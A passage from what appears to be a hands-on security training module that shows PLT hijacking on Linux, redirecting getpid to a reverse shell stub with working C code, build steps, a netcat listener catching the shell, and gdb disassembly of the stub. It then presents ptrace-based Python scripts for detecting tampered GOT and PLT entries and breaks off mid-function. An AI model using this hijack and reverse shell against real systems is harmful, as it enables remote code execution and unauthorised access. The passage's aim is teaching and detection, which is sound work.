The following diagram shows how we will overwrite the jump in the PLT so it no longer redirects execution to the address in the GOT but instead transfers control to the reverse shell stub (the same one used in the previous section).

![Disassembly view showing .plt stubs (puts/getpid/fclose). The getpid@plt entry’s jmp target 0x558bb2b4e050 is redirected via a dashed arrow to a “Reverse Shell Stub” that pushes rax, rcx, rdx, rsi, rdi, r11, then xors rax,rax, indicating a PLT hijack to shellcode.](images/module-316-015.png)

All of the code shown here is contained in the `/home/lab_adm/htb/plt_hijack/plt_hijack.c` source file. The source code reuses functions from the previous GOT hijacking example, notably:

| Function | Purpose |
|----------|---------|
| `memwrite(void *addr, char *ptr, size_t len)` | Writes `len` bytes from `ptr` directly into the memory at `addr` using `/proc/self/mem`. Useful for modifying the memory of the current process. |
| `get_base_addr(void)` | Returns the base address of the running executable by reading `/proc/self/maps`. Helps locate where the executable is loaded in memory. |
| `get_plt_section(void)` | Finds and returns the address of the `.plt` section of the current ELF binary. Useful for locating procedure linkage table entries for dynamic functions. |
| `resolve_addr(void* addr)` | Resolves a function pointer or address to its symbol name using `dladdr()`. Useful for debugging or symbol resolution at runtime. |

Since we're now attacking the PLT, we'll implement two functions: `patch_plt_entry` and `dump_and_hook_plt`.

`patch_plt_entry` patches a PLT entry so that it jumps to another address instead of the GOT entry it is supposed to jump to. The function constructs a 14-byte patch consisting of a 6-byte `JMP [RIP+0]` instruction followed by an 8-byte absolute address placeholder for the stub's address, to which `stub_addr` is written through `/proc/pid/mem` (via `memwrite`).

```c
static void patch_plt_entry(void* plt_entry, void* stub_addr) {
    
    /* JMP [RIP+0] (FF 25 00 00 00 00) + 8-byte absolute address */
    unsigned char patch[14];
    patch[0] = 0xFF;
    patch[1] = 0x25;
    patch[2] = 0x00;
    patch[3] = 0x00;
    patch[4] = 0x00;
    patch[5] = 0x00;
    
    /* place 64-bit absolute address after the 6 bytes */
    uint64_t addr64 = (uint64_t)(uintptr_t)stub_addr;
    memcpy(patch + 6, &addr64, sizeof(addr64));

    memwrite(plt_entry, (char*)patch, sizeof(patch));
}
```

`dump_and_hook_plt` walks the PLT region at `plt_addr` (later retrieved with `get_plt_section`), scans for the `jmpq` opcode (`0xFF 0x25`), computes the PLT slot address and the corresponding GOT slot by reading the 32-bit relative offset, dereferences the GOT slot to obtain the current function pointer, and resolves that pointer to a symbol name via `resolve_addr`, which internally uses `dladdr`. This way, the program's output also shows the PLT entry that was patched and the address to which execution is now redirected, as we did in the GOT hijacking example.

Here, we choose to hijack only the PLT entry for the `getpid` function. Thus, any invocation of `getpid` should result in the execution of the reverse shell stub. The PLT-level patch is done using `patch_plt_entry`.  

```c
static void dump_and_hook_plt(void* plt_addr, size_t bytes) {
    if (!plt_addr) {
        printf("no plt\n");
        return;
    }

    unsigned char *p = (unsigned char*)plt_addr;
    size_t i = 0;
    int hooked = 0;

    while (i + 6 <= bytes) {
        if (p[i] == 0xFF && p[i+1] == 0x25) {
            int32_t rel;
            memcpy(&rel, p + i + 2, sizeof(rel));

            uintptr_t jmp_site = (uintptr_t)(p + i);
            uintptr_t got_slot = jmp_site + 6 + (uintptr_t)rel;

            uintptr_t func_ptr = 0;
		  
            func_ptr = *(uintptr_t*)(got_slot);
            const char *sym = resolve_addr((void*)func_ptr);

            printf("jmpq at %p -> GOT slot %p -> target 0x%" PRIxPTR, (void*)jmp_site, (void*)got_slot, (uintptr_t)func_ptr);
            if (sym) printf(" (%s)", sym);
            printf("\n");

            if (sym && strcmp(sym, "getpid") == 0) {
                ++hooked;
                void *stub_addr = (void*)stub;
                printf("[*] patching PLT entry %p -> %p\n", (void*)jmp_site, stub_addr);
                patch_plt_entry((void*)jmp_site, stub_addr);
                printf("[+] patched\n");
            }

            i += 6;
        } else {
            ++i;
        }
    }

    if (!hooked) {
        printf("[!] no getpid PLT entry found/resolved yet.\n");
    }
}
```

The `main` function retrieves the PLT section address with `get_plt_section()` and scans the first 1024 bytes of that section to locate the `getpid` PLT entry via `dump_and_hook_plt`. Once found, the entry is patched by the same function, and `getpid` is called to trigger the execution of the stub and the establishment of the reverse shell. We will also add a `getchar` to wait for user input before calling `getpid`.

```c
int main(void) {

    void *plt = get_plt_section();
    printf(".plt section found at %p\n", plt);

    dump_and_hook_plt(plt, 0x400);

  	getchar();
    printf("-> calling getpid() now\n");
    getpid(); // triggers the reverse shell stub

    return 0;
}
```
We will compile the program, without lazy binding, as follows.


```shell
lab_adm@ubuntu:~/htb/plt_hijack$ nasm -f elf64 reverse_shell_stub.S -o reverse_shell_stub.o

lab_adm@ubuntu:~/htb/plt_hijack$ gcc ./plt_hijack.c reverse_shell_stub.o -o ./plt_hijack -ldl
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note: As shown in the previous section, the IP address used by the payload must be adapted to the hexadecimal format shown earlier in <code>reverse_shell_stub.S</code> and patched into the stub before assembling/linking.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">If compiling with lazy binding enabled, an initial call to <code>getpid()</code> is required to resolve its address, so that <code>dump_and_hook_plt</code> can locate the corresponding PLT entry.
</p>
    </div>
</div>

Running `plt_hijack` clearly shows the location of each function stub in the PLT and the address of the GOT slot to which the function is redirected. We can clearly see that the `getpid` entry has been patched to redirect to `0x564020f759e0`.

```shell
lab_adm@ubuntu:~/htb/plt_hijack$ ./plt_hijack 
.plt section found at 0x564020f75020
jmpq at 0x564020f75026 -> GOT slot 0x564020f77f30 -> target 0x0
jmpq at 0x564020f75030 -> GOT slot 0x564020f77f38 -> target 0x7f060955d280 (putchar)
jmpq at 0x564020f75040 -> GOT slot 0x564020f77f40 -> target 0x7f060955b420 (_IO_puts)
jmpq at 0x564020f75050 -> GOT slot 0x564020f77f48 -> target 0x7f06095bb0c0 (getpid)
[*] patching PLT entry 0x564020f75050 -> 0x564020f759e0
[+] patched
jmpq at 0x564020f75060 -> GOT slot 0x564020f77f50 -> target 0x7f0609558dd0 (fclose)
jmpq at 0x564020f75070 -> GOT slot 0x564020f77f58 -> target 0x7f0609606c90 (__stack_chk_fail)
jmpq at 0x564020f75080 -> GOT slot 0x564020f77f60 -> target 0x7f06095efae0 (mmap64)
jmpq at 0x564020f75090 -> GOT slot 0x564020f77f68 -> target 0x7f0609538c90 (_IO_printf)
jmpq at 0x564020f750a0 -> GOT slot 0x564020f77f70 -> target 0x7f06096cade0 (dladdr)
jmpq at 0x564020f750b0 -> GOT slot 0x564020f77f78 -> target 0x7f06095e5a20 (close)
jmpq at 0x564020f750c0 -> GOT slot 0x564020f77f80 -> target 0x7f0609559630 (fgets)
jmpq at 0x564020f750d0 -> GOT slot 0x564020f77f88 -> target 0x7f060965adf0
jmpq at 0x564020f750e0 -> GOT slot 0x564020f77f90 -> target 0x7f06095e46c0 (__xstat64)
jmpq at 0x564020f750f0 -> GOT slot 0x564020f77f98 -> target 0x7f060953a270 (__isoc99_sscanf)
jmpq at 0x564020f75100 -> GOT slot 0x564020f77fa0 -> target 0x7f06095e4720 (__fxstat64)
jmpq at 0x564020f75110 -> GOT slot 0x564020f77fa8 -> target 0x7f0609562310 (fseek)
jmpq at 0x564020f75120 -> GOT slot 0x564020f77fb0 -> target 0x7f06095efb90 (__munmap)
jmpq at 0x564020f75130 -> GOT slot 0x564020f77fb8 -> target 0x7f06095e4f00 (__open64)
jmpq at 0x564020f75140 -> GOT slot 0x564020f77fc0 -> target 0x7f0609559910 (fopen)
jmpq at 0x564020f75150 -> GOT slot 0x564020f77fc8 -> target 0x7f0609539410 (perror)
jmpq at 0x564020f75160 -> GOT slot 0x564020f77fd0 -> target 0x7f060955a300 (fwrite)
jmpq at 0x564020f75170 -> GOT slot 0x564020f77ff8 -> target 0x7f060951df10 (__cxa_finalize)
-> calling getpid() now
```

On the listening port side, the reverse shell connection was successfully established.

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
Connection received on 10.129.201.127 36206
id
uid=1000(lab_adm) gid=1000(lab_adm) groups=1000(lab_adm),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),116(lxd)
```

Let's examine what happened more closely with `gdb`. We launch `plt_hijack` under the debugger in quiet mode. Once the program reaches `getchar` and waits for user input, we break into it using `Ctrl + C` to regain control over the debugger.

```shell
lab_adm@ubuntu:~/htb/plt_hijack$ gdb -q ./plt_hijack
Reading symbols from ./plt_hijack...
(No debugging symbols found in ./plt_hijack)

(gdb) r
Starting program: /home/lab_adm/htb/plt_hijack/plt_hijack 
.plt section found at 0x555555555020
jmpq at 0x555555555026 -> GOT slot 0x555555557f28 -> target 0x0
jmpq at 0x555555555030 -> GOT slot 0x555555557f30 -> target 0x7ffff7e48280 (putchar)
jmpq at 0x555555555040 -> GOT slot 0x555555557f38 -> target 0x7ffff7e46420 (_IO_puts)
jmpq at 0x555555555050 -> GOT slot 0x555555557f40 -> target 0x7ffff7ea60c0 (getpid)
[*] patching PLT entry 0x555555555050 -> 0x5555555559f0
[+] patched
jmpq at 0x555555555060 -> GOT slot 0x555555557f48 -> target 0x7ffff7e43dd0 (fclose)
jmpq at 0x555555555070 -> GOT slot 0x555555557f50 -> target 0x7ffff7ef1c90 (__stack_chk_fail)
jmpq at 0x555555555080 -> GOT slot 0x555555557f58 -> target 0x7ffff7edaae0 (mmap64)
jmpq at 0x555555555090 -> GOT slot 0x555555557f60 -> target 0x7ffff7e23c90 (_IO_printf)
jmpq at 0x5555555550a0 -> GOT slot 0x555555557f68 -> target 0x7ffff7fb5de0 (dladdr)
jmpq at 0x5555555550b0 -> GOT slot 0x555555557f70 -> target 0x7ffff7ed0a20 (close)
jmpq at 0x5555555550c0 -> GOT slot 0x555555557f78 -> target 0x7ffff7e44630 (fgets)
jmpq at 0x5555555550d0 -> GOT slot 0x555555557f80 -> target 0x7ffff7f45df0
jmpq at 0x5555555550e0 -> GOT slot 0x555555557f88 -> target 0x7ffff7e4d560 (getchar)
jmpq at 0x5555555550f0 -> GOT slot 0x555555557f90 -> target 0x7ffff7ecf6c0 (__xstat64)
jmpq at 0x555555555100 -> GOT slot 0x555555557f98 -> target 0x7ffff7e25270 (__isoc99_sscanf)
jmpq at 0x555555555110 -> GOT slot 0x555555557fa0 -> target 0x7ffff7ecf720 (__fxstat64)
jmpq at 0x555555555120 -> GOT slot 0x555555557fa8 -> target 0x7ffff7e4d310 (fseek)
jmpq at 0x555555555130 -> GOT slot 0x555555557fb0 -> target 0x7ffff7edab90 (__munmap)
jmpq at 0x555555555140 -> GOT slot 0x555555557fb8 -> target 0x7ffff7ecff00 (__open64)
jmpq at 0x555555555150 -> GOT slot 0x555555557fc0 -> target 0x7ffff7e44910 (fopen)
jmpq at 0x555555555160 -> GOT slot 0x555555557fc8 -> target 0x7ffff7e24410 (perror)
jmpq at 0x555555555170 -> GOT slot 0x555555557fd0 -> target 0x7ffff7e45300 (fwrite)
jmpq at 0x555555555180 -> GOT slot 0x555555557ff8 -> target 0x7ffff7e08f10 (__cxa_finalize)
^C
Program received signal SIGINT, Interrupt.
0x00007ffff7ed01f2 in __GI___libc_read (fd=0, buf=0x555555559890, nbytes=1024) at ../sysdeps/unix/sysv/linux/read.c:26
26      ../sysdeps/unix/sysv/linux/read.c: No such file or directory.
```

Next, we retrieve the runtime address of the PLT section:

```shell
(gdb) main info sec

<SNIP>

 [11]     0x555555555020->0x555555555180 at 0x00001020: .plt ALLOC LOAD READONLY CODE HAS_CONTENTS
 
<SNIP>
```

We will then display the first 20 instructions located at that address (`0x555555555020`):

```shell
(gdb) x/20i 0x555555555020

   0x555555555020:      push   QWORD PTR [rip+0x2efa]        # 0x555555557f20
   0x555555555026:      jmp    QWORD PTR [rip+0x2efc]        # 0x555555557f28
   0x55555555502c:      nop    DWORD PTR [rax+0x0]
   0x555555555030 <putchar@plt>:        jmp    QWORD PTR [rip+0x2efa]        # 0x555555557f30 <putchar@got.plt>
   0x555555555036 <putchar@plt+6>:      push   0x0
   0x55555555503b <putchar@plt+11>:     jmp    0x555555555020
   0x555555555040 <puts@plt>:   jmp    QWORD PTR [rip+0x2ef2]        # 0x555555557f38 <puts@got.plt>
   0x555555555046 <puts@plt+6>: push   0x1
   0x55555555504b <puts@plt+11>:        jmp    0x555555555020
   0x555555555050 <getpid@plt>: jmp    QWORD PTR [rip+0x0]        # 0x555555555056 <getpid@plt+6>
   0x555555555056 <getpid@plt+6>:       lock pop rcx
   0x555555555058 <getpid@plt+8>:       push   rbp
   0x555555555059 <getpid@plt+9>:       push   rbp
   0x55555555505a <getpid@plt+10>:      push   rbp
   0x55555555505b <getpid@plt+11>:      push   rbp
   0x55555555505c <getpid@plt+12>:      add    BYTE PTR [rax],al
   0x55555555505e <getpid@plt+14>:      (bad)  
   0x55555555505f <getpid@plt+15>:      (bad)  
   0x555555555060 <fclose@plt>: jmp    QWORD PTR [rip+0x2ee2]        # 0x555555557f48 <fclose@got.plt>
   0x555555555066 <fclose@plt+6>:       push   0x3
```

We can clearly see that the PLT slot for `getpid` differs from the others and has been altered. The jump points to the RIP-relative address `0x555555555050`, which redirects to `0x555555555056`. At `0x555555555056`, we actually have the address pointing to the stub:

```shell
(gdb) x/g 0x555555555056
0x555555555056 <getpid@plt+6>:  0x00005555555559f0
```

This is indeed the address of the reverse shell stub, whose instructions can effectively be observed:

```shell
(gdb) disas 0x00005555555559f0
Dump of assembler code for function stub:
   0x00005555555559f0 <+0>:     push   rax
   0x00005555555559f1 <+1>:     push   rcx
   0x00005555555559f2 <+2>:     push   rdx
   0x00005555555559f3 <+3>:     push   rsi
   0x00005555555559f4 <+4>:     push   rdi
   0x00005555555559f5 <+5>:     push   r11
   0x00005555555559f7 <+7>:     xor    rax,rax
   0x00005555555559fa <+10>:    mov    rdi,rax
   0x00005555555559fd <+13>:    mov    rsi,rdi
   0x0000555555555a00 <+16>:    mov    rdx,rsi
   0x0000555555555a03 <+19>:    add    rax,0x29
   0x0000555555555a07 <+23>:    add    rdi,0x2
   0x0000555555555a0b <+27>:    add    rsi,0x1
   0x0000555555555a0f <+31>:    syscall 
   0x0000555555555a11 <+33>:    xchg   rdi,rax
   0x0000555555555a13 <+35>:    xor    rax,rax
   0x0000555555555a16 <+38>:    mov    rsi,rax
   0x0000555555555a19 <+41>:    mov    rdx,rsi
   0x0000555555555a1c <+44>:    push   rdx
   0x0000555555555a1d <+45>:    mov    DWORD PTR [rsp-0x4],0x7fc9810a
   0x0000555555555a25 <+53>:    mov    WORD PTR [rsp-0x6],0x5c11
   0x0000555555555a2c <+60>:    mov    WORD PTR [rsp-0x8],0x2
   
   <SNIP>
```


# PLT & GOT Hijacking - Detection with Ptrace
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in one of the <strong>previous sections</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **plt_hijack**: `/home/lab_adm/htb/plt_hijack/plt_hijack`
- **check_plt**: `/home/lab_adm/htb/plt_hijack/check_plt.py`
- **got_hijack**: `/home/lab_adm/htb/got_hijack/got_hijack`
- **check_got.py**: `/home/lab_adm/htb/got_hijack/got_hijack.py`
- **tracing_utils.py**: `/home/lab_adm/htb/utils/tracing_utils.py`

---

## GOT Hijacking Detection with a Helper Script

Now that we have seen how GOT and PLT hijacking operates, let us examine how to detect this kind of injection using two simple Python verification scripts that check the integrity of a specific entry within the GOT.

By monitoring the system calls emitted by the `got_hijack` executable, we observe that it invokes the `connect` system call at some point. Our strategy is, therefore, simple: implement a Python script that continuously monitors `got_hijack`'s system calls and, when it invokes `connect`, inspects the state of its Global Offset Table to determine whether it has been corrupted or not.

```shell
lab_adm@ubuntu:~/htb/got_hijack$ strace ./got_hijack

<SNIP>

socket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3
connect(3, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("10.129.201.127")}, 16
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The complete script is located at <code>/home/lab_adm/htb/got_hijack/got_hijack.py</code>.
	  </p>
    </div>
</div>

The script will use the `ptrace` system call to monitor system calls made by a target program, whose path will be specified as the first command-line argument. 

After importing the `tracing_utils` module from `/home/lab_adm/htb/utils/tracing_utils.py`, the script forks to create two processes. The child process, acting as the `tracee`, invokes `PTRACE_TRACEME` to enable tracing by the parent and then replaces itself with the target program using `execvp`.

The parent process, serving as the `tracer`, waits for the child to pause, sets tracing options with `PTRACE_SETOPTIONS` and `PTRACE_O_TRACESYSGOOD` for detailed system call notifications, and uses `PTRACE_SYSCALL` to intercept and inspect the child's system calls.

<details>
  <summary><i>Click here to see a detailed explanation of the functions and structures contained in the <code>tracing_utils</code> module (<code>/home/lab_adm/htb/utils/tracing_utils.py</code>).</i></summary>

  | Function / Structs                                                      | Description                                                                                                                                                     |
| ------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `user_regs_struct`                                                        | Defines a ctypes structure representing minimal x86_64 CPU registers needed for ptrace, including `orig_rax` to track syscalls.                                 |
| `peekdata(pid, addr)`                                                     | Reads a single 64-bit word from the memory of the traced process at the given virtual address using `PTRACE_PEEKDATA`.                                          |
| `read_bytes_from_pid(pid, addr, size)`                                    | Reads arbitrary bytes from the traced process memory, fetching data word by word and assembling them into a byte array.                                         |
| `getregs(pid)`                                                            | Retrieves the current CPU registers of the traced process using `PTRACE_GETREGS`, returning a `user_regs_struct`.                                               |
| `read_maps(pid)`                                                          | Parses `/proc/pid/maps` to obtain the memory layout of the traced process, including start/end addresses, permissions, and mapped paths.                      |
| `find_exe_base(pid)`                                                      | Finds the base virtual address of the main executable in the traced process by comparing mapped regions to `/proc/pid/exe`.                                   |
| `map_for_addr(pid, addr)`                                                 | Returns the memory mapping (start, end, permissions, path) that contains a specific virtual address in the traced process.                                      |
| `parse_hex(s)`                                                            | Converts a string representing a number in hexadecimal or decimal format into an integer.                                                                       |
| `is_pie(exe_path)`                                                        | Determines whether the given ELF executable is position-independent (PIE) by reading its ELF header and checking `e_type`.                                      |
| `collect_expected_relocs_from_file(exe_path, sections, exe_base, is_pie)` | Scans PLT sections of an ELF file for `jmp [rip+rel32]` instructions and returns a mapping of runtime addresses to relocation info, adjusted for PIE if needed. |
| `parse_elf_plt_sections(exe_path)`                                        | Parses an ELF file to locate `.plt` and `.plt.sec` sections, returning their names, virtual addresses, offsets, and sizes for later analysis.                   |

</details>


<br>

The first part of our script will consist of the body of the `list_got_entries_at_moment` function. This function is responsible for listing the GOT entries at a specific moment, in this case, when the `connect` system call is triggered. The function resolves the executable path, determines whether it is PIE, parses its PLT sections, and collects the expected relocations. For each PLT entry, it calculates the corresponding GOT slot, reads its value from the process memory, maps it to a loaded module, and outputs the mapping. The function flags any GOT entries that do not point to standard libraries such as `libc` or `libdl` as potentially suspicious. 

`list_got_entries_at_moment` also pauses the child process after completing the GOT dump, preserving its state at that precise moment. This allows for later inspection of memory and other runtime artifacts before they are modified or freed, effectively temporarily freezing the child during the `connect` system call.

```python
def list_got_entries_at_moment(pid):
    try:
        exe_path = os.readlink(f"/proc/{pid}/exe")
        exe_base = tu.find_exe_base(pid)
        is_pie = tu.is_pie(exe_path)
        sections = tu.parse_elf_plt_sections(exe_path)
        expected = tu.collect_expected_relocs_from_file(exe_path, sections, exe_base, is_pie)
    
    except Exception:
        return

    if not expected:
        return

    for plt_addr, (rel32, _) in sorted(expected.items()):
        got_slot = plt_addr + 6 + rel32
        
        try:
            ptr = tu.peekdata(pid, got_slot)
        
        except Exception:
            try:
                b = tu.read_bytes_from_pid(pid, got_slot, 8)
                ptr = int.from_bytes(b, "little")
            except Exception:
                ptr = 0

        m = tu.map_for_addr(pid, ptr)
        mpath = m[3] if m else "unknown"
        
        if not ("libc" in mpath or "libdl" in mpath):
            print(f"  [!] suspicious GOT entry at {got_slot:#x}")

        print(f"PLT@{plt_addr:#x} -> GOT@{got_slot:#x} -> {mpath}")

    input("\nPress Enter to resume the process...")
    tu.ptrace(tu.PTRACE_SYSCALL, pid, 0, 0)
```

The second portion of the script is its `main` function. `main` runs a target program under `ptrace` and monitors its `connect` system calls. To do so, it forks a child process (`tracee`) to execute the target while the parent acts as a `tracer`. The tracer actively waits for the tracee to stop, sets appropriate `ptrace` options to catch syscall entries, and enters a monitoring loop. As soon as a `connect` syscall is triggered, it prints the syscall's arguments and calls `list_got_entries_at_moment` to inspect the process's GOT entries. The tracer also ensures to cleanly detach from the tracee if the latter is interrupted.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: You'll notice the usage of <code>ptrace_safe</code>. This wrapper around <code>ptrace</code> (defined in <code>tracing_utils</code>) enhances ergonomics by notably checking for errors and raising an <a href="https://docs.python.org/3/library/exceptions.html#OSError">OSError</a> when a failure occurs.</p>
    </div>
</div>


```python
def main():
    if len(sys.argv) < 2:
        print("Usage: sudo python3 monitor_connect_got_on_connect.py /path/to/program")
        sys.exit(1)

    prog = sys.argv[1]
    args = sys.argv[1:]

    pid = os.fork()
    if pid == 0:
        # Child: allow parent to trace and exec
        tu.ptrace_safe(tu.PTRACE_TRACEME, 0, 0, 0)
        os.execvp(prog, args)
    else:
        # Parent: tracer
        _, status = os.waitpid(pid, 0)   # child stopped on execve
        # Enable syscall-stop detection
        try:
            tu.ptrace(tu.PTRACE_SETOPTIONS, pid, 0, tu.PTRACE_O_TRACESYSGOOD)
        except Exception:
            pass

        # Begin tracing syscalls
        tu.ptrace_safe(tu.PTRACE_SYSCALL, pid, 0, 0)

        expecting_entry = True
        try:
            while True:
                wpid, status = os.waitpid(pid, 0)
                if wpid != pid:
                    continue
                if os.WIFEXITED(status) or os.WIFSIGNALED(status):
                    print("[*] traced process exited")
                    break

                if os.WIFSTOPPED(status):
                    sig = os.WSTOPSIG(status)

                    is_syscall_stop = (sig & 0x80) != 0

                    if is_syscall_stop:
                        regs = tu.getregs(pid)
                        if expecting_entry and regs.orig_rax == tu.CONNECT_SYSCALL:

                            ts = time.strftime("%Y-%m-%d %H:%M:%S")
                            print(f"\n\n[{ts}] PID {pid}: connect() ENTRY — fd={regs.rdi}, sockaddr=0x{regs.rsi:x}, addrlen={regs.rdx}")

                            list_got_entries_at_moment(pid)
                        
                        expecting_entry = not expecting_entry

                        # Continue tracing syscalls
                        tu.ptrace(tu.PTRACE_SYSCALL, pid, 0, 0)

                    else:
                        # Non-syscall stop (signal); forward it so child behaves normally
                        try:
                            tu.ptrace(tu.PTRACE_SYSCALL, pid, 0, sig)
                        except Exception:
                            tu.ptrace(tu.PTRACE_SYSCALL, pid, 0, 0)
        except KeyboardInterrupt:
            print("\n[*] interrupted — detaching")
            try:
                tu.ptrace(tu.PTRACE_DETACH, pid, 0, 0)
            except Exception:
                pass
```

Let's now run the script against `got_hijack` to verify the integrity of its GOT entries. The `got_hijack` binary is compiled in normal mode, i.e., without lazy binding.

```shell
lab_adm@ubuntu:~/htb/got_hijack$ sudo python3 ./check_got.py ./got_hijack 

.plt section found at 0x564e91a16020
jmpq at 0x564e91a16026 -> GOT slot 0x564e91a18f28 -> target 0x0
jmpq at 0x564e91a16030 -> GOT slot 0x564e91a18f30 -> target 0x7fa96a0a1280 (putchar)
jmpq at 0x564e91a16040 -> GOT slot 0x564e91a18f38 -> target 0x7fa96a09f420 (_IO_puts)
jmpq at 0x564e91a16050 -> GOT slot 0x564e91a18f40 -> target 0x7fa96a0ff0c0 (getpid)
[*] patching GOT slot 0x564e91a18f40 -> 0x564e91a16980
[+] patched
jmpq at 0x564e91a16060 -> GOT slot 0x564e91a18f48 -> target 0x7fa96a09cdd0 (fclose)
jmpq at 0x564e91a16070 -> GOT slot 0x564e91a18f50 -> target 0x7fa96a14ac90 (__stack_chk_fail)
jmpq at 0x564e91a16080 -> GOT slot 0x564e91a18f58 -> target 0x7fa96a133ae0 (mmap64)
jmpq at 0x564e91a16090 -> GOT slot 0x564e91a18f60 -> target 0x7fa96a07cc90 (_IO_printf)
jmpq at 0x564e91a160a0 -> GOT slot 0x564e91a18f68 -> target 0x7fa96a20ede0 (dladdr)
jmpq at 0x564e91a160b0 -> GOT slot 0x564e91a18f70 -> target 0x7fa96a129a20 (close)
jmpq at 0x564e91a160c0 -> GOT slot 0x564e91a18f78 -> target 0x7fa96a09d630 (fgets)
jmpq at 0x564e91a160d0 -> GOT slot 0x564e91a18f80 -> target 0x7fa96a19edf0
jmpq at 0x564e91a160e0 -> GOT slot 0x564e91a18f88 -> target 0x7fa96a0a6560 (getchar)
jmpq at 0x564e91a160f0 -> GOT slot 0x564e91a18f90 -> target 0x7fa96a1286c0 (__xstat64)
jmpq at 0x564e91a16100 -> GOT slot 0x564e91a18f98 -> target 0x7fa96a07e270 (__isoc99_sscanf)
jmpq at 0x564e91a16110 -> GOT slot 0x564e91a18fa0 -> target 0x7fa96a128720 (__fxstat64)
jmpq at 0x564e91a16120 -> GOT slot 0x564e91a18fa8 -> target 0x7fa96a0a6310 (fseek)
jmpq at 0x564e91a16130 -> GOT slot 0x564e91a18fb0 -> target 0x7fa96a133b90 (__munmap)
jmpq at 0x564e91a16140 -> GOT slot 0x564e91a18fb8 -> target 0x7fa96a128f00 (__open64)
jmpq at 0x564e91a16150 -> GOT slot 0x564e91a18fc0 -> target 0x7fa96a09d910 (fopen)
jmpq at 0x564e91a16160 -> GOT slot 0x564e91a18fc8 -> target 0x7fa96a07d410 (perror)
jmpq at 0x564e91a16170 -> GOT slot 0x564e91a18fd0 -> target 0x7fa96a09e300 (fwrite)
jmpq at 0x564e91a16180 -> GOT slot 0x564e91a18ff8 -> target 0x7fa96a061f10 (__cxa_finalize)

-> calling getpid() now (should run stub if hooked)


[2025-09-28 00:13:41] PID 179654: connect() ENTRY — fd=3, sockaddr=0x7ffd89f5cfd8, addrlen=16
  [!] suspicious GOT entry at 0x564e91a18f28
PLT@0x564e91a16026 -> GOT@0x564e91a18f28 -> unknown
PLT@0x564e91a16030 -> GOT@0x564e91a18f30 -> /usr/lib/x86_64-linux-gnu/libc-2.31.so
PLT@0x564e91a16040 -> GOT@0x564e91a18f38 -> /usr/lib/x86_64-linux-gnu/libc-2.31.so
  [!] suspicious GOT entry at 0x564e91a18f40
PLT@0x564e91a16050 -> GOT@0x564e91a18f40 -> /home/lab_adm/htb/got_hijack/got_hijack
PLT@0x564e91a16060 -> GOT@0x564e91a18f48 -> /usr/lib/x86_64-linux-gnu/libc-2.31.so
PLT@0x564e91a16070 -> GOT@0x564e91a18f50 -> /usr/lib/x86_64-linux-gnu/libc-2.31.so
PLT@0x564e91a16080 -> GOT@0x564e91a18f58 -> /usr/lib/x86_64-linux-gnu/libc-2.31.so

<SNIP>

[*] traced process exited
```

Two GOT entries are flagged as suspicious. The first, at `0x564e91a18f28`, points to an unknown location, making the corresponding module unidentifiable. Examining the output of `./got_hijack` reveals that this entry does not reference any valid function (`0x0`) and can therefore be ignored. The second entry, however, maps to `/home/lab_adm/htb/got_hijack/got_hijack`. This is considered suspicious in this context, as it corresponds to the GOT entry of `getpid`, which should normally belong to `/usr/lib/x86_64-linux-gnu/libc-2.31.so` as well.

---

## PLT Hijacking Detection with a Helper Script

In this section, we will examine how to craft a Python script that can help us verify the integrity of a process's PLT and detect if any entries have been corrupted. The proof-of-concept script presented here is located at `/home/lab_adm/htb/plt_hijack/check_plt.py`.

We will start by implementing the `validate_plt_entries` function. For each PLT entry, this function reads its first six bytes and verifies that the jump opcode is correct (corresponding to a `jmp` instruction) and that the 32-bit relative offset matches the expected value from the original ELF file. If the offset is zero, it checks for an absolute jump, which often indicates redirection to injected code. Here, we want to ensure that only the entries expected to redirect to `libc` are intact, so we will restrict the verification to stubs that are supposed to redirect to `libc` only. Any redirection, incorrect opcode, unexpected offset, or target mapped outside expected memory regions is flagged as `suspicious`.

```python
def validate_plt_entries(pid, exe_path, exe_base, pie, expected_map):
    print("[*] connect syscall encountered — validating PLT entries...")
    suspicious = 0

    for plt_addr, (expected_rel32, file6bytes) in expected_map.items():
        try:
            mem6 = read_bytes_from_pid(pid, plt_addr, 6)
        except Exception as e:
            print(f"[!] cannot read PLT@{hex(plt_addr)}: {e}")
            continue

        if len(mem6) < 6:
            continue
        if mem6[0] != 0xFF or mem6[1] != 0x25:
            print(f"[!] PLT@{hex(plt_addr)}: first two bytes != FF 25 (got {mem6[:2].hex()}) — SUSPICIOUS")
            suspicious += 1
            continue

        mem_rel32 = struct.unpack_from("<i", mem6, 2)[0]
        if mem_rel32 != expected_rel32:
            if mem_rel32 == 0:
                try:
                    following8 = read_bytes_from_pid(pid, plt_addr + 6, 8)
                    abs_addr = struct.unpack_from("<Q", following8, 0)[0]
                    print(f"[!] PLT@{hex(plt_addr)}: patched with absolute-jump -> {hex(abs_addr)}")
                    suspicious += 1
                except Exception as e:
                    print(f"[!] PLT@{hex(plt_addr)}: mem_rel32==0 but cannot read 8 bytes: {e}")
                    suspicious += 1
            else:
                expected_target = plt_addr + 6 + expected_rel32
                mem_target = plt_addr + 6 + mem_rel32
                print(f"[!] PLT@{hex(plt_addr)}: rel32 mismatch file->{expected_rel32} (target {hex(expected_target)}) vs mem->{mem_rel32} (target {hex(mem_target)})")
                suspicious += 1
        else:
            got_target = plt_addr + 6 + mem_rel32
            mp = map_for_addr(pid, got_target)
            if not mp:
                print(f"[!] PLT@{hex(plt_addr)}: target {hex(got_target)} not mapped")
                suspicious += 1
            elif exe_path not in (mp[3], "") and "libc" not in mp[3]:
                print(f"[!] PLT@{hex(plt_addr)}: target {hex(got_target)} mapped in {mp[3]} (unexpected)")
                suspicious += 1

    if suspicious == 0:
